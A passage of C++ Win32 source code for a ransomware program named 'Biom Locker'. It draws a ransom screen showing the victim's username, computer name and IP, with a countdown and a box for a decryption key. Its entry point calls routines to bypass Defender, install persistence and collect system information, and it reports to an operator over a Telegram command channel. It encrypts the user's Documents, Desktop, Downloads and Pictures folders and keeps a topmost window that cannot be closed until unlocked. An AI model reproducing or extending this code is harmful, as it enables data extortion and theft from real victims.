                    HBRUSH fg = CreateSolidBrush(RGB(0, 255, 0)); FillRect(dc, &fill, fg); DeleteObject(fg);
                    
                    wchar_t prog[32]; swprintf(prog, 32, L"%d%% COMPLETE", g_decrypt_progress);
                    SetTextColor(dc, RGB(0, 255, 0));
                    f = CreateFontW(20, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                    old = (HFONT)SelectObject(dc, f);
                    DrawTextW(dc, prog, -1, &bar, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                    SelectObject(dc, old); DeleteObject(f);
                } else {
                    SetTextColor(dc, RGB(255, 0, 0));
                    HFONT f1 = CreateFontW(56, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                    HFONT old = (HFONT)SelectObject(dc, f1);
                    RECT rt = r; rt.top = 60;
                    DrawTextW(dc, L"BIOM LOCKER", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
                    SelectObject(dc, old); DeleteObject(f1);
                    
                    SetTextColor(dc, RGB(200, 200, 200));
                    HFONT f2 = CreateFontW(18, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                    old = (HFONT)SelectObject(dc, f2);
                    RECT r2 = r; r2.top = 130;
                    DrawTextW(dc, L"> YOUR FILES HAVE BEEN ENCRYPTED <", -1, &r2, DT_CENTER | DT_SINGLELINE);
                    
                    std::wstring data_str = L"User: " + g_username + L" | PC: " + g_compname + L" | IP: " + g_ip;
                    RECT r_data = r; r_data.top = 160;
                    SetTextColor(dc, RGB(255, 50, 50));
                    DrawTextW(dc, data_str.c_str(), -1, &r_data, DT_CENTER | DT_SINGLELINE);
                    
                    SelectObject(dc, old); DeleteObject(f2);
                    
                    if (!g_input_enabled) {
                        SetTextColor(dc, RGB(255, 200, 0));
                        HFONT f3 = CreateFontW(24, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                        old = (HFONT)SelectObject(dc, f3);
                        RECT r3 = r; r3.top = r.bottom / 2 - 20;
                        int mins = g_delay_seconds / 60, secs = g_delay_seconds % 60;
                        wchar_t time_str[64]; swprintf(time_str, 64, L"WAIT: %02d:%02d", mins, secs);
                        DrawTextW(dc, time_str, -1, &r3, DT_CENTER | DT_SINGLELINE);
                        SelectObject(dc, old); DeleteObject(f3);
                    } else {
                        SetTextColor(dc, RGB(0, 255, 0));
                        HFONT f3 = CreateFontW(22, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                        old = (HFONT)SelectObject(dc, f3);
                        RECT r3 = r; r3.top = r.bottom / 2 - 80;
                        DrawTextW(dc, L"ENTER DECRYPTION KEY:", -1, &r3, DT_CENTER | DT_SINGLELINE);
                        SelectObject(dc, old); DeleteObject(f3);

                        RECT box = { r.right / 2 - 150, r.bottom / 2 - 20, r.right / 2 + 150, r.bottom / 2 + 30 };
                        HBRUSH bg = CreateSolidBrush(RGB(10, 10, 10));
                        HBRUSH oldb = (HBRUSH)SelectObject(dc, bg);
                        HPEN pen = CreatePen(PS_SOLID, 2, RGB(255, 0, 0));
                        HPEN oldp = (HPEN)SelectObject(dc, pen);
                        Rectangle(dc, box.left, box.top, box.right, box.bottom);
                        SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg); DeleteObject(pen);

                        SetTextColor(dc, RGB(255, 255, 255));
                        HFONT f_input = CreateFontW(24, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                        old = (HFONT)SelectObject(dc, f_input);
                        std::wstring masked(g_input.size(), L'*');
                        RECT rt_input = box; DrawTextW(dc, masked.c_str(), -1, &rt_input, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                        SelectObject(dc, old); DeleteObject(f_input);

                        g_btn_rect = { r.right / 2 - 100, box.bottom + 40, r.right / 2 + 100, box.bottom + 70 };
                        SetTextColor(dc, RGB(255, 100, 100));
                        HFONT f_link = CreateFontW(16, 0, 0, 0, FW_NORMAL, TRUE, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, L"Consolas");
                        old = (HFONT)SelectObject(dc, f_link);
                        DrawTextW(dc, L"[ FORGOT PASSWORD? ]", -1, &g_btn_rect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                        SelectObject(dc, old); DeleteObject(f_link);
                    }
                }
            } else {
                SetTextColor(dc, RGB(0, 255, 0));
                HFONT f3 = CreateFontW(40, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                HFONT old = (HFONT)SelectObject(dc, f3);
                RECT r3 = r; r3.top = r.bottom / 2;
                DrawTextW(dc, L"DECRYPTION SUCCESSFUL", -1, &r3, DT_CENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f3);
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::seconds(2));
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            }
        } else {
            SetTextColor(dc, RGB(0, 255, 0));
            HFONT f = CreateFontW(24, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            DrawTextW(dc, L"INITIALIZING...", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f);
        }
        EndPaint(h, &ps); return 0;
    }
    case WM_CLOSE: {
        if (g_unlocked) { DestroyWindow(h); }
        return 0;
    }
    case WM_DESTROY: PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(h, m, wParam, lParam);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"BiomMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    srand((unsigned int)time(NULL));

    BypassDefender(); 
    InstallPersistence();
    CollectSystemInfo();
    
    StartPlanet();
    JiggleMouse();
    
    std::thread(Watchdog).detach();
    std::thread(TelegramLoop).detach();
    
    SendTelegramMessage(GetSystemInfoString() + L"\nФайлы зашифрованы. Жду команды...", true);

    std::thread([]{
        wchar_t profile[MAX_PATH];
        if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
            for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
                fs::path p = std::wstring(profile) + sub;
                std::error_code ec;
                if (fs::exists(p, ec)) EncryptDirectory(p);
            }
        }
    }).detach();

    WNDCLASSW wc = {0}; wc.lpfnWndProc = WndProc; wc.hInstance = hInst; wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = MAIN_CLASS; RegisterClassW(&wc);
    
    int screenW = GetSystemMetrics(SM_CXSCREEN), screenH = GetSystemMetrics(SM_CYSCREEN);
    int winW = 800, winH = 500;
    int posX = (screenW - winW) / 2, posY = (screenH - winH) / 2;

    g_hwnd = CreateWindowExW(WS_EX_TOPMOST, MAIN_CLASS, L"Biom Locker", WS_OVERLAPPEDWINDOW | WS_VISIBLE, posX, posY, winW, winH, nullptr, nullptr, hInst, nullptr);
    SetTimer(g_hwnd, 1, 100, nullptr);

    MSG msg;
    while (GetMessage(&msg, nullptr, 0, 0)) { TranslateMessage(&msg); DispatchMessage(&msg); }
    return 0;
}
